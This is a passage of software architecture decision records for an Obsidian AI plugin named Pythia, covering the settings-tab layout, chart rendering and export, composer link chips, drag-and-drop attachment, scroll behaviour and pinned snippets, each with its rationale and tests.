| **History and storage** | how much is kept, where, at what cost | conversations folder · message cap · history limit + size readout · archive toggle · archive folder |
| **Troubleshooting** | when it is not working | debug mode |

Four rules hold it together:

- **Every section opens with one sentence naming its remit.** Extended from the embedding block, which was the only part of the tab that did this. The test requires it, because a section with no sentence to write has no remit — that is how "Behaviour" happened.
- **Only "New conversations" rows are overridable, and every one of them says so.** `overridable()` appends one shared sentence; a test fails if a row there loses it *or* a row elsewhere gains it. This is what moved `customInstructions` out of the defaults: it applies to conversations already underway, so it is not something a new conversation "starts with".
- **A folder lives with the feature that writes to it.** "Vault folders" is gone. The archive folder sits under the toggle that writes to it (a test pins the adjacency), the indexed folders stay in the vault-context block, and the conversations and default-notes pickers — `scopeSignature`'s two skip folders — repaint the index status row, which closes review #367's remainder.
- **One model row, for the provider chosen above it.** Three providers with a default model each meant three headings; another provider's model is now reached by switching the provider, stated in the row's own description. The row is rebuilt rather than mutated on a provider change: its options, its stored value and its custom-id input all belong to one provider, and a half-updated row is how the three copies drifted.

**Structure.** `settings.ts` is a ~90-line shell holding the section order, the numeric fields' flush on close, and nothing else; a test fails on a `new Setting(` in it. Each section is a module under `ui/settings/`, taking one `SettingsContext` — the plugin, the debounced save, the numeric-commit registry, and `refreshIndexStatus`. That last field is the reason the context exists rather than a widening argument list: the status row is created by the embedding section and two *other* sections hold controls that invalidate it. The section grammar (`section()`, `overridable()`) lives in `ui/settings/section.ts`, apart from the plugin-bound helpers, so `embeddingSettings.ts` can use it without importing the modal-carrying ones. The locale strings split the same way, into `locales/settings.{en,de}.ts` — both locale files sat just under the 600-line default, and the section intros are the strings that would have broken it (the per-feature split of review #301, again).

**What did not change.** Every setting's meaning, every stored key, every default. `renderEmbeddingSettings`, `renderGlossarySettings`, `renderPricingSettings`, `renderConversationCapSetting` and `renderVaultIndexStatus` keep their behaviour; the embedding block gained only `section()` for its two headings and a `return` of the refresh it already built. No price table (ADR-163), no "Enter sends" toggle (D-10), no setting added or removed.

**The trade-off, stated.** Web search is now spread across three sections: the key is a connection, "research mode on" is a per-conversation default, auto-arm and results-per-query are global rules. One consistent axis costs a feature its contiguity. The alternative — a "Web search" section — is the grouping this ADR removes, and the descriptions cross-reference in both directions.

**Not done.** No search field, no tabs or nested navigation, no collapse-by-default, no "Advanced" fold: Obsidian's settings pane is a single scroll and core plugins do none of these, so a plugin that does stops feeling native. Recorded as D-44. The one-row "Troubleshooting" section is deliberate and is not the "Defaults" mistake repeated — it sits last and governs nothing above it, where "Defaults" held the single choice deciding which of the three sections *preceding* it mattered.

**Guards.** `tests/settingsIA.test.ts` (16): every section has a heading, a non-empty intro and at least one control; every "New conversations" row carries the inheritance sentence and no row elsewhere does; `customInstructions` and debug mode are in the sections that own them; one model row, naming its provider; temperature and effort gated against that provider's default model (`claude-sonnet-5` takes effort but no temperature, so the unsupported suffix replaces the sentence); the archive folder sits directly under its toggle; the two skip-folder pickers pass `refreshIndexStatus`; no `createEl("h3")` anywhere in the settings tab and `setHeading()` in exactly one module; the eight renderers in the documented order, with the embedding block before the two sections that repaint its status row. The rules scan a comment-stripped copy of each file, because each names the construct it forbids in its own prose. Verified by breaking five of them at once — five failed, eleven passed. `scripts/check-file-size.mjs` loses the `settings.ts` entry: the ratchet only ever goes down, and this one reaches zero.

---

### ADR-210 — A chart is a fenced block Pythia draws, and a picture on the clipboard

*2026-09-23*

**Context.** Research mode (Tavily) routinely brings back numeric data: prices across vendors, figures per year, shares of a market. Until now it could only land as prose or a markdown table. A table is fine to read and poor to hand on — the user wanted to put the finding in a document, and a table pasted into Word or Google Docs is a table, not a picture of the comparison. The ask was specific: answer with a chart, and let it be copied out.

**Decision — Pythia draws the SVG itself.** Three options were weighed and two rejected on evidence rather than taste:

- **Mermaid.** Obsidian 1.13.7 bundles Mermaid 11.13.0, which does have `xychart-beta`, `pie`, `radar` and `sankey`, so "charts for free" was real. Two things sank it. Obsidian 1.13 added a **per-vault Mermaid trust guard** (`mermaid-vault-trust` in localStorage, `G1()` in app.js): until the user clicks Allow once, *every* Mermaid block renders as a security box with the source in a `<pre>`, which is a poor first meeting with a feature that is supposed to produce a picture. And `xychart-beta` has no legends, no data labels, no grouped series and no pie — so the chart types the ask actually named were not all there.
- **A charting library.** The plugin ships no UI dependency and a library solves neither the theming problem (Obsidian tokens, live theme switching) nor the export one.
- **Our own SVG**, which is what shipped: the layout is pure arithmetic with no DOM, so the things that actually go wrong — a bar escaping its plot, a pie whose arcs do not close, an axis that lies — are unit-testable.

**The block is the artifact.** A chart is a fenced ` ```pythia-chart ` block inside the assistant message's own `content`. The alternative considered was a `Message.charts` field with a `⟦chart:N⟧` marker, mirroring the proven citation design (ADR-153). It was rejected because `NoteWriter.appendConversationSlice` and `conversationArchive.archiveNoteContent` write `msg.content` verbatim: a saved conversation would have carried a dead marker and lost the data — which is half of what the user asked for. The block also gets persistence, re-render on reload, and copy for free, with no new field, no `sanitizeConversationFields` branch, and no second marker grammar.

**The chart replaces the table by default, not by decree.** "Instead of, not as well as" is the load-bearing sentence of the standing rule — left to itself a model draws the chart *and* writes the table, which doubles the answer and makes the reader check one against the other. But `CHART_WHEN_INSTRUCTION` sits **after** the conversation's own system prompt and after the user's custom instructions, so a flat "never" made it the later and more emphatic voice: a standing "always show the numbers too" had to argue with it, and so did a plain request in the chat. It now carves the user out explicitly — *if the user asks for the table as well, give them both, their request wins* — and says the rule is about duplication rather than about tables, since a table of different numbers was never the problem. A rule Pythia wrote must not outrank what the user asked for.

**Two doors, one validator.** `parseChartSpec` (`services/chartSpec.ts`) is the only place a chart is decided to be one. The model reaches it either by writing the block (the standing `CHART_WHEN_INSTRUCTION`) or by calling `render_chart`. The tool earns its place by doing the one thing the prompt cannot: returning `Error: "series[0].values" has 1 entry but "categories" has 2` so the model fixes the spec in the same turn. Every rejection names the offending field, because the string goes to the model and has to be actionable; caps are named rather than silently applied; and the spec is built fresh rather than spread, so an unknown key — a hardcoded series `color` above all — is dropped instead of reaching `Message.content`, where it would survive into a vault note and defeat the theme for good.

**Where the block goes came free.** `BaseProvider`'s `fullText` and the view's token callback consume the same stream, and `handleToolCalls` runs *between* rounds — so at the moment a tool call fires, the characters emitted so far are exactly the text before it. A counter wrapped around `appendToken` is the whole mechanism. Splicing inside `BaseProvider` was considered and rejected: it would change the loop all three providers share, for a worse position than the view can record for nothing.

**Three consequences that are easy to miss**, each tested: the commit path uses `content` (the spliced string) everywhere, or a chart renders once and vanishes from the stored message; `if (!fullText)` becomes `if (!content)`, because a turn whose only output is a chart said nothing in words and would otherwise be dropped as an empty reply; and the model comparison places charts through the same `acceptChartCall`, since one model reaching for a chart and another not is part of what a comparison is for. The title prompt deliberately keeps `fullText` — a title comes from what the answer *said*, and a chart's JSON is noise in that digest.

**It renders outside the panel too.** `main.ts` gains the plugin's first `registerMarkdownCodeBlockProcessor`. This is a real widening of the plugin's footprint — it runs on every note in the vault, not only inside Pythia's leaf — and it is taken deliberately: without it a copied block is dead text everywhere but here, and a conversation saved to a note keeps the numbers while losing the picture. `NoteWriter.appendConversationSlice` had to move its `**Pythia:**` label onto its own line for a message that opens with a fence, or the fence never opens.

**Colour, and the one exception to hard rule 3.** Axes, gridlines and labels carry classes over Obsidian tokens. A series swatch is the one thing on screen with no token to be, so `ui/chart/palette.ts` derives it — and is the single module in the plugin allowed to name a colour, with `tests/chartRules.test.ts` failing on a colour literal anywhere else under `ui/chart/`. The swatches arrive as `--p-chart-cN` custom properties on the `<svg>` root and are applied by `.p-chart-cN` rules in `styles.css`, so no colour appears in the markup and a theme change repaints the chart.

Two wrong derivations were tried first and are worth recording. **Aiming at a contrast ratio per series inverted on a dark theme**: `#1a1a1a` sits at a relative luminance of 0.010, so a swatch needs only L≈0.14 to clear 3.2:1 against it where the same ratio against white demands L≈0.28 — the dark theme ended up with the muddier colours of the two. **Ranking by HSL lightness** failed differently: luminance depends on hue as much as on lightness, so a yellow and a purple at one lightness came out 1.03:1 apart, which is to say indistinguishable. The ladder is now in WCAG's shifted luminance (`L + 0.05`), where a fixed ratio between two rungs *is* a fixed contrast between two series, and `CHART_HUES` is interleaved against it so that any two series are separated by brightness, by hue, or by both — not just consecutive ones. The floor is **3:1**, WCAG 2.2 §1.4.11, the same number and reasoning ADR-198 established for the search field's rule, recomputed by the tests from the measured grounds in `tests/fixtures/themeGrounds.ts`.

**Series 1 is deliberately not `var(--color-accent)`.** Hard rule 6 governs accent-*coloured surfaces* — a filled button, a selected segment — and a chart series is not one. The accent is user-chosen and can be any hue, so using it here would collide with whichever neighbour happened to share it, in a way neither Pythia nor the user could see coming.

**Addendum (same day): the error card's `<pre>` needed the same opt-out.** `decorateCodeBlocks`' first pass selects `pre:not([data-decorated])` across the whole subtree and only skips mermaid and plantuml ancestors — so a chart Pythia could not draw had its source block framed as a code block, labelled "code" and given a second copy button beside the one the card already offers. Marking that `<pre>` is the decorator's own documented opt-out, and the same one the card uses on its container. `tests/chartCard.test.ts` now runs the real sequence — processor draws the card, `decorateCodeBlocks` sweeps the same subtree — for both a drawn chart and a broken one.

**Responsive, not pan-scrolled — deliberately unlike ADR-004.** A diagram overflows and pans because Mermaid decided how big it is. We decide, so there is nothing to scroll: the card lays out to the width it is given and a `ResizeObserver` re-lays it out. Many categories are answered by thinning the tick labels, not by a scrollbar. The card sets `data-decorated` as its **first** act, because the processor names its container `.block-language-pythia-chart` — exactly what `decorateCodeBlocks`' diagram branch matches, where `stampSvgSize` would pin a hard pixel width and undo all of it.

**A bar chart's axis always includes zero.** A bar's length reads as its magnitude, so an axis starting at 90 turns a 2% difference into a doubling. That is not a judgement left to the model. A line chart shows change rather than magnitude and keeps its own range; a gap (`null`) breaks a line rather than being bridged, because joining across a missing year would draw a trend nobody reported.

**The PNG is the point, and one fact dictates its whole shape.** A CSS custom property does not cross the `<img>` boundary: an SVG rasterised through an `Image` is its own document, cannot see the page's stylesheet, and would export black on transparent. `inlineChartColors` clones the tree and writes resolved values in as attributes — taking each swatch straight off the root's inline style rather than through the CSSOM, so the export is right even where `getComputedStyle` is not. Three residues, each deliberate: the font is rewritten to a generic system stack, because that isolated document loads no theme webfont and hard rule 2 forbids embedding one (recorded as D-47); a background is painted in, because transparency looks right on a white page and unreadable on a dark slide; and `blob:` is used over `data:` to avoid base64 inflation and percent-encoding bugs with the umlauts and em-dashes that appear in real labels.

**`ClipboardItem` is handed the blob unresolved.** Safari requires `clipboard.write` to be reached inside the user gesture that started it, and awaiting the rasterisation first spends that gesture — the write then fails on iOS alone, which is the worst kind of bug to find. The text fallback is not optional and is not hidden on mobile: a control that quietly does nothing is worse than one that says what it did instead.

**One clipboard helper, at last.** `copyWithFeedback` sat private inside `ui/CodeBlockDecorator.ts` while CLAUDE.md described it as the shared button, and four other surfaces hand-rolled their own. A second flavour of an already-quintuplicated helper is how the sixth copy gets written, so it moved to `ui/clipboard.ts`; the code blocks now use it, and the remaining four are named in a guard list that may only shrink.

**Structure.** `sidebar.ts` sat at exactly its grandfathered ceiling of 1716 lines, so this work could not add a line to it. The `onToolCall` closure became `ui/ToolCallController.ts` — a pure refactor in its own commit — taking 120 lines with it, and the controller also took the stream counter that tells a chart where it belongs, since "where we are in the answer" and "what the call left behind" are one responsibility. The feature then spent 7 lines back on the commit path, so the ceiling is set once against the finished state at 1603: a ceiling lowered halfway through a change and breached by the rest of it guards nothing.

**Guards.** `tests/chartSpec.test.ts` (36) and `tests/chartSplice.test.ts` (11) on the boundary and the placement; `tests/chartLayout.test.ts` (43) on the geometry; `tests/chartPalette.test.ts` (24), which recomputes contrast from the measured grounds so weakening a swatch fails; `tests/chartCard.test.ts` (15) and `tests/chartExport.test.ts` (9); `tests/chartSend.test.ts` (8) on the splice through the real view; and `tests/chartRules.test.ts` (17), which fails in the forbidden direction on a colour literal outside `palette.ts`, a `createEl("svg")` that would render nothing, a sixth hand-rolled clipboard copy, and an awaited blob.

**Not done.** No scatter or stacked-area (D-50). No setting to turn charts off (D-46). No chart during streaming — the block reads as raw JSON until the answer commits (D-48). No PNG written into the vault, which would be the codebase's first binary vault write; a refused clipboard falls back to the source block instead (D-49).

---

### ADR-211 — The note you attach stays visible where you attached it

*2026-09-23*

**Context.** Typing `#` and picking a note **deleted the `#query` you had typed** (`InlineSuggest.attach`) and put the note in the reference row instead. Text vanished from under the cursor and reappeared somewhere else, with nothing connecting the two. The ask was simply that the filename stay where you put it.

**Decision — the picker leaves an Obsidian wikilink behind.** `[[Q3 revenue]]`, at the cursor, spaced off from the words either side.

The form was not the obvious one. `#Q3 revenue` would mirror the gesture, but the user bubble renders through `MarkdownRenderer.render` and **Obsidian renders `#word` as a tag** — and tags cannot contain spaces, so `Compare #Q3 revenue with last year` would paint a tag chip `#Q3` and drop `revenue` out as bare text. A wikilink has no such collision, and it renders in the sent turn as a link that opens the note, which makes the message still useful to reread.

**The objection to wikilinks dissolved once detection was settled.** The worry was that Pythia could not tell a link you typed from one it wrote. It does not have to: **a token is matched by the literal text Pythia inserted, never by a pattern.** That is not merely convenient — it is required. A basename may contain spaces and brackets, so no regex can say where `[[Q3 revenue]]` ends in a sentence that continues after it.

**Presence is counted, not tested.** Two notes in different folders can share a basename and therefore a token. Deleting one occurrence must detach one note, not both, so occurrences are allocated to tracked notes in order (`tokensPresent`).

**It is a sync, not a one-way detach.** Every input event makes `contextNotes` match the links actually present, in both directions — so an undo that brings a link back re-attaches its note rather than leaving the composer disagreeing with the row above it. The cost is one string scan per note *this composition* attached: proportional to what the user did, never to the vault (principle 5).

**Tracking clears on send, and that is what resolves the scope tension.** A note attached from the composer is conversation-scoped — `contextNotes`, injected every turn, unchanged by this ADR — which sounds incompatible with "delete the link and it detaches": an edit three turns later could drop a note earlier answers were built on. It cannot. Sending clears the composer, so the link is gone and the tracking with it; deletion only ever detaches while you are still typing the message that attached it, which is exactly the correction case. Afterwards the pill is the only handle, as it was before.

**Two removal surfaces, one hook.** The reference pill's × and the context inspector's × both detach a note, and both now clear its link out of the composer. The inspector was the one that mattered: without the hook its removal would silently undo itself, because the next keystroke would see the link still there and re-attach the note.

**`InlineSuggest` is untouched.** It already removes its own `#query` and leaves the cursor there, which is precisely where the link goes. The trigger text belongs to the picker; the link belongs to `ComposerAttachments`.

**Structure.** `sidebar.ts` sat at exactly its ceiling again (1603), so `renderReferencePills` — 83 lines — became `ui/ReferenceRowController.ts`, which is also the right home for the × hook. 1603 → 1525, the number set once against the finished state. The controller is constructed where its DOM goes rather than in the block below it: those controllers are built after `buildInputArea` because they need `this.inputEl` and `this.sendBtn`, this one needs neither, and mounting it before it existed is how 85 tests failed on the first attempt.

**Guards.** `tests/composerTokens.test.ts` (22) on the pure rules — spaced insertion, an edited link, an undo, two notes sharing a basename, a link the user typed themselves. `tests/composerAttachments.test.ts` (14) drives the real view: the link lands at the cursor, deleting it detaches, an undo re-attaches, both × surfaces clear it, a note attached by other means is left alone, and a send ends the composer's claim on the note without detaching it.

**Not done.** The link is plain text in a `<textarea>`, so it carries no tint, icon or single-press delete. A real pill would need either a mirrored overlay behind a transparent textarea or a `contenteditable`, and the latter puts `composerKeys.ts` (Enter vs Cmd+Enter, IME composition, ADR-187's Scope send), the placeholder, autoresize and the soft-keyboard inset all back in play. Recorded as D-52.

### ADR-212 — A vault note looks like a vault note, however it arrived

*2026-09-25*

**Context.** ADR-193 gave every reference the icon of the control that brought it in: `file-text` for a note you attached, `library` for one vault context retrieved, `save` for one this conversation wrote. The rule was sound for the toolbar — the icon on a pill matched the button you pressed — but it made **the same file look like three different things** depending on its route. A note attached on Monday and retrieved on Tuesday changed its glyph in between, and a reader scanning the reference row saw three kinds of object where there was one: a Markdown note from their vault.

**Decision — one icon, `VAULT_NOTE_ICON` = `library`, for every vault note.** Attached (`#` or the paperclip), auto-retrieved, cited under an answer, written by the conversation, listed in the context inspector, named as a chart source. `SOURCE_ICONS.note`, `.auto` and `.output` all resolve to it; the keys stay separate because callers still mean different things by them (removable or not; detach or delete the file).

**The route is carried by style, not by the glyph.** The auto-retrieved pill was already `.p-wikilink--auto` with no × (ADR-183): read-only, visibly different. That stays, and it is the whole of the distinction now. A second glyph was a weaker signal than the missing control anyway — an icon says what a thing is, not what you may do with it.

**What keeps its own icon.** The template (`layout-template`), the web (`globe`) and the rewrite target (`pencil-line`). A template is a vault file too, but it is not a *source* the answer draws on; it framed the answer, and ADR-140's sources row already sets it apart. The paperclip on the attach button and the floppy on the save button stay: they are verbs, drawn by the design system (`ui/toolbarIcons.ts`), not references.

**A sent message shows its links the same way.** A `[[Name]]` the user sent — the link ADR-211's `#` picker leaves — is drawn with the library icon ahead of its name by `decorateNoteLinks`. **The stored text does not change**: `[[Name]]` is what the model reads (it ties the sentence to the attached note's block), what a saved or archived note keeps as a working link, and what ADR-211's literal matching depends on. The icon adds no text, so the favorite, fork and merge painters — which match on text — see the bubble exactly as before.

**Prompt quality: unchanged.** Icons never reach the model, and nothing about which notes are included, or their budgets, depends on a glyph.

**Guards.** `tests/linkIcons.test.ts` fails if `note`, `auto` or `output` stop sharing `VAULT_NOTE_ICON`, if it stops being `library`, if the template, web or rewrite icon collapses into it, or if `decorateNoteLinks` adds text, marks a web link, or stacks a second icon on a re-render.

### ADR-213 — A note in the composer is a chip, and a chip reads as its link

*2026-09-25*

**Context.** ADR-211 left the note you attach with `#` in the composer as `[[Q3 revenue]]` — plain text in a `<textarea>`, with no icon, no tint and no single-press delete. D-52 recorded why: a textarea cannot hold styled content, and a `contenteditable` puts the send shortcut, IME composition, the placeholder, autoresize and the keyboard inset back in play. The ask now is that the note appear as its name with the library icon (ADR-212) while you write.

**Decision — the composer is a `contenteditable` (`ui/ComposerField.ts`) that holds text and chips.** A chip is `<span class="p-composer-chip" contenteditable="false" data-token="[[Name]]">` with the vault-note icon and the name. A non-editable island is one atom to the browser: one Backspace removes it, the caret cannot enter it, and undo restores it whole.

**The contract: the field reads as the text the textarea held.** `composerText` (`ui/composerText.ts`) walks the DOM and returns a string in which **a chip is exactly its token**. Everything downstream reads that string — the send path, ADR-211's literal count (`tokensPresent`, unchanged), and the model. **Prompt quality therefore cannot change with the composer**: the message stored and sent for "Compare [chip] with last year" is `Compare [[Q3 revenue]] with last year`, byte for byte what the textarea produced. The ADR-211 tests pass against the new field without a changed assertion, which is the evidence.

**Browsers disagree about what a line is, so all their shapes read the same.** Chrome wraps a new line in a `<div>`, WebKit may use `<br>`, and under `white-space: pre-wrap` a Shift+Enter or a set value is a literal `\n`. All three read as one `\n`; a block's trailing `<br>` — the placeholder a browser leaves to keep an empty line open — reads as nothing; `&nbsp;` reads as a space. An empty block still starts a line, so an empty line the user made survives. Offsets are in the text, never the DOM (`textOffset` / `domPosition`), and a caret inside a chip snaps to its end.

**It keeps a textarea's surface** — `value`, `selectionStart`, `setSelectionRange`, `disabled`, `focus` — so `InlineSuggest`, `ComposerSend` and the optimizer needed a type change and two call sites each, not a rewrite. `composerKeyAction` is unchanged: `isComposing` and Enter behave the same on an editing host. `ComposerSend`'s focus check reads the editing host, which is what `activeElement` is.

**Edits go through `execCommand` because only those are undoable.** Deprecated, and still the only way into an editable element's native undo stack — and undo is what ADR-211's sync turns into a re-attach. Chips go in by `insertHTML` (every string escaped: `<` is legal in a note name), text by `insertText`, deletions by `delete`. The icon cannot be hand-written into markup, so it is drawn onto any chip that arrives without one. Where `execCommand` is missing (a test DOM) the same edit is made on the DOM, without undo.

**A whole value re-draws tracked links as chips.** Setting `value` (a restored draft, a prefill, an optimizer rewrite) turns each occurrence of a token the composition is tracking back into its chip (`partsFor`, over `ComposerAttachments.chips()`). A `[[link]]` the user typed stays text: only what Pythia inserted is a chip, the same line ADR-211 drew for counting.

**The clipboard speaks text.** Copy and cut write the selected TEXT, so a chip pastes into a note as its `[[link]]`. Paste and drop insert `text/plain` only — no markup, colour or image reaches the field.

**No JS resize any more.** The textarea needed a height computed from `scrollHeight`; a div grows with its content, so `min-height` (2 lines) and `max-height` (5 lines, then it scrolls) do the whole job and `autoResizeTextarea` with its line-height cache is gone. The placeholder is a `::before` drawn out of flow, keyed on `is-empty` — set from the text, because an emptied field still holds a placeholder `<br>` and would never match `:empty`.

**Verified in a real browser, not only in happy-dom.** The real `ComposerField` + `ComposerAttachments`, bundled into a harness page and driven in Chromium: `insertHTML` keeps `contenteditable="false"`; the text reads `Compare [[Q3 revenue]] with last year` with the caret after the chip; one Backspace removes the chip and detaches the note; the browser's undo restores it — icon included — and re-attaches the note; Enter (a `<div>`) and Shift+Enter (a literal `\n`) read as lines; an emptied field reads `""` and shows the placeholder. **Not verified on iOS.** WebKit's caret next to a non-editable island, autocorrect and the soft keyboard's return key need a pass on the phone before this ships.

**Guards.** `tests/composerText.test.ts` (15): each browser's line shape, the placeholder `<br>`, `&nbsp;`, a chip reading as its token, every offset round-tripping, a caret never inside a chip, `partsFor`. `tests/composerAttachments.test.ts` gains 9: the chip's icon, name and token; the sent message is the link text; deleting the chip detaches; a restored draft re-chips; a typed link stays text; the placeholder; disabled; copy yields the link; paste is text only. The ADR-211 suite passes unchanged.

**Closes D-52.**

### ADR-214 — Notes dragged from the vault attach where they are dropped

*2026-09-25*

**Context.** ADR-213 made the composer a `contenteditable` with chips. The ask now is that a note can be dragged from the vault — the file explorer, search, a tab, a link — onto the composer to attach it, rather than only picked with `#` or the paperclip.

**What a drag carries was read, not guessed.** From Obsidian 1.13.7's own `DragManager` (`app.js` in the installed `.asar`):

| dragged from | `dragManager.draggable` | `text/plain` |
|---|---|---|
| a file | `{ type: "file", file }` | `obsidian://open?vault=…&file=…` (also `text/uri-list`) |
| several selected items | `{ type: "files", files }` | one URL per **file** — folders are left out |
| a folder | `{ type: "folder", file }` | the folder's **name** only |
| a link | `{ type: "link", file }` (`file` null when unresolved) | its URL, or the bare linktext |

So the text alone cannot resolve a folder or the folders of a mixed selection; only the draggable can. **But `dragManager` is not public API.**

**Decision — read both, trust neither** (principle 1). `ui/noteDrop.ts` takes the draggable only through `instanceof TFile` / `TFolder` checks — an object shaped like a file is not one — and falls back to the drag's text, accepting only `obsidian://open` URLs **for this vault** (a path from another vault means nothing here) and `[[links]]`, each resolved against the vault (path, path + `.md`, then `getFirstLinkpathDest`). A folder expands to its Markdown and PDF notes through `getFilesInFolder`, exactly what the `#` picker's "attach all" does; order is kept and a note is named once. If `dragManager` disappears in a later Obsidian, a single file or a link still attaches through the text, and nothing throws.

**A drop is a `#` pick.** The field takes the drop, focuses, puts the caret at the point under the pointer (`caretPositionFromPoint` / `caretRangeFromPoint` → `textOffset`), and hands the paths to `ComposerAttachments.attach` — the same call the picker makes. So a dropped note is the same chip, the same spacing, the same undoable `insertHTML`, the same ADR-211 tracking and detach-on-delete. There is no second attach path to drift.

**Obsidian's modifier keeps its meaning.** Every view's container is an Obsidian drop target; `View.handleDrop` opens a dropped file in that tab when the drop lands on the header, or when **⇧ (macOS) / Alt (elsewhere)** is held. A plain drop on our content is therefore ours to claim — the composer calls `preventDefault` on `dragover` and `drop`, and Obsidian's handler, which runs after ours in the bubble and checks `defaultPrevented`, stands down. With the modifier held the composer does not claim it, so "open in this tab" still works over Pythia (`wantsOpenInTab`).

**While hovering, the field says it will take the drop**: `.is-drop-target`, a 1px dashed accent outline inside its own box — no fill, no shadow (hard rules 3 and 4), nothing moves. During `dragover` the drag's text is unreadable by design, so hover is decided from the draggable alone; a drop decided only by its text (the fallback) lands without the hover hint.

**Two things that were wrong before, fixed with it.** The composer's text drop ignored `disabled`, so text could land in the field while an answer streamed; now nothing lands. And a text drop went in at the last caret rather than where it was dropped; now both land at the pointer.

**Verified.** In Chromium, through the harness around the real `ComposerField` + `ComposerAttachments` (ADR-213): dropping at the pixel between "Compare" and "with" in an unfocused field gives `Compare [[Q3 revenue]] with last year`, focus in the field, the caret after the chip, the note attached; one undo removes the chip and detaches the note; the hover outline computes to 1px dashed accent. **Not verified in Obsidian itself** — the draggable came from the test, not from a real drag out of the explorer — **and not on iPad**, where Obsidian's drag works differently.

**Guards.** `tests/noteDrop.test.ts` (20): every draggable shape and every non-note one, including an object shaped like a file; URLs for this vault and another, `[[links]]` with heading/block/alias, malformed text; folders expanded to notes only; order and dedupe; no `dragManager` at all; the modifier per platform; and in the real view — hover claims and marks, a drop makes the chip and attaches, a folder makes one chip per note, the modifier leaves the drop to Obsidian, plain text drops as text, and nothing lands while streaming.

### ADR-215 — A card is revealed whole, once it is built

*2026-09-25*

**Context.** When the model calls a note-writing tool (a template's `write_mode`: create, rewrite, prepend), a confirmation card with *Create* / *Cancel* goes into the conversation and the answer waits for the press. At rest the card sat partly below the fold — label cut, buttons hidden. `ToolCallController.runWrite` created the card **empty**, set `messagesEl.scrollTop = messagesEl.scrollHeight`, and only then added the label and buttons, so the scroll was measured against a card with no height. `runSearch` did the same. The cut-off card (ADR-162) and the rewrite proposal (ADR-178) were painted under a finished answer with no scroll at all. The direct `scrollTop` write also went around the view's `isScrolling` flag, the thing that tells Pythia's scrolls from the user's.

**Decision — one rule: measure the card once it is built, and scroll only as far as it takes to show all of it** (`revealDelta`, with a `--s3` margin; a card taller than the view shows its top, where the label says what the buttons are for). Rects against the scroller, never `scrollIntoView`, which on iOS scrolls the wrong ancestor (as `scrollToMessage` already notes).

**Forced or not is the card's to say.**
- **The write confirmation is forced.** The answer is paused on it; a user who scrolled up to reread must still see that a decision is waiting, or the conversation looks hung. After a forced reveal, following resumes — the card is where the answer continues.
- **A search status, the cut-off card and the rewrite card are not.** They follow a user who is following the answer, and leave one who scrolled up to read where they are. A status is not worth yanking the view for.

**The scroll state is one object.** `autoScroll`, `isScrolling`, the scroll listener and `scrollToBottom`'s body lived as loose fields and branches in `sidebar.ts`; `ChatScroll` (`ui/chatScroll.ts`) now owns "following", both ways Pythia moves the view (to the bottom, to a card), and the flag that keeps Pythia's own moves from reading as the user's. `sidebar.ts` 1505 → 1499, which is what let the fix land under the ratchet.

**Verified.** In Chromium with real layout: the old order leaves the card's bottom 44px below the view; reveal-after-build shows it whole, even with following off. `tests/chatScroll.test.ts` (10): the delta in every direction, following stopped by the user and not by Pythia, unforced reveals respecting a scrolled-up user, a forced one overriding it — and the regression itself: the write card is revealed exactly once, forced, with its label and both buttons already in it. That last test fails on the old controller, which never revealed a built card.

### ADR-216 — Pin a piece of an answer to the top of the conversation

*2026-09-25*

**Context.** A conversation moves on and the thing you are working from — a passage, a code block, a chart, a table — scrolls away; the only ways back were scrolling and the `#` navigator. The ask: select text, or use an action on a rendered block, and pin it at the top as a floating overlay. User decisions: **floating** and collapsible; **several** pins, one shown at a time; **saved** with the conversation; sources **text, code, charts and diagrams, tables**.

**Precedent.** ADR-057 removed a pinned summary band because a band that never scrolls away costs sidebar height permanently. A pin the user chose is legitimate where an automatic band was not — but it answers the same cost: **collapsed, it is one line**, and the chat is padded by exactly that line's measured height (`--p-pin-strip-h`), so nothing is hidden under it at scroll 0. An expanded pin floats over the chat on purpose, capped at 45% of it with its own scroll.

**Decision — a pin is a SNAPSHOT.** `Conversation.pins?: Pin[]`, `Pin = { id, messageId, kind, source, occurrenceIndex?, createdAt }`. `source` is what that block's Copy copies at the moment of pinning. A reference to the live DOM or to an offset in `Message.content` would break on re-render, retry, deleting the exchange or keeping a comparison candidate; a snapshot survives all four, and `messageId` is only where ↗ jumps back to — a pin whose message is gone says so (`pinGone`), never silently. Pins never enter the prompt, like merge links and glossary definitions.

**One builder per source, shared by Copy and Pin** (`ui/pinSources.ts`): `codeBlockSource`, `diagramSource`, `tableMarkdown`, and a chart card's `chartSourceOf` (its `formatChartBlock(spec)`). The code and diagram Copy buttons were switched to them, and a table in an answer gains Copy beside its Pin for the same reason — "what Copy copies" and "what a pin stores" are one answer. The builders read `textContent`, not `innerText`: the exact characters with no dependence on layout (happy-dom's `innerText` dropped a `<pre>`'s line breaks, which is how the difference surfaced).

**Where pins come from.**
- The **selection strip**'s *Pin*, for assistant content only, gated exactly like Fork and Merge. To fit it, `SelectionController` got one `addBtn` for its nine copy-pasted buttons and one `readAssistantSelection` (trimmed text · message · occurrence) now shared by Fork, Merge and Pin — 587 → 526 lines.
- A **pin icon beside Copy** on code blocks, diagrams, chart cards and tables — added by `decorateCodeBlocks(…, onPin)`, which only the answer's render passes. A chart is drawn by the global code-block processor, which cannot be handed a pin; the card records its source instead, and the decorator adds the pin (a vault note never runs the decorator, so its charts get none). A pin's own body is decorated WITHOUT `onPin`: not a place to pin from.

**The strip** (`ui/PinController.ts`, the shared accordion of ADR-192): kind + one-line excerpt as the title (`pinExcerpt`: a text's first line, code's first line of code, a chart's title, a table's header row). Collapsed it carries **‹ n/m ›** and **↗** only — measured in a 340px panel, all six controls squeezed the title to "Text · the …" — and **copy** and **✕** come with the open pin. Flat: the accordion's opaque ground and hairline, **no shadow** (hard rule 4); z-index 15, above the `#` trigger and below the navigator and the conversation panel. Which pin is shown and whether it is open are view state, never written. A text pin is shown as plain text: a selection is not Markdown, and a leading `#` must stay a `#`.

**Limits are refused, never applied quietly** (principle 2, ADR-174): `PIN_LIMIT` 5 per conversation and `PIN_MAX_CHARS` 20 000 per pin, each with a Notice naming the number. `normalizePins` drops malformed entries at load but does NOT enforce the limits — another device or version may have written more, and a load never deletes what the user pinned. A pinned conversation is protected from the history limit, like a starred one.

**Every jump clears the strip.** Five surfaces hand-rolled `offsetTop - 8` (message, favorite, fork origin, merge link, summary card), and each would have landed its target under the pin. `scrollChatTo` in `ui/chatScroll.ts` is now the one jump: 8px below whatever floats over the chat's top, MEASURED, so an expanded pin counts for its full height. ↗ collapses the pin before it jumps.

**Caught while building.** Three new strings were written with `{n}`; `t()` replaces only `{{n}}`, so the user would have read "{n}/{m}". The pin tests caught one; `tests/i18n.test.ts` now fails on any single-brace placeholder in any locale.

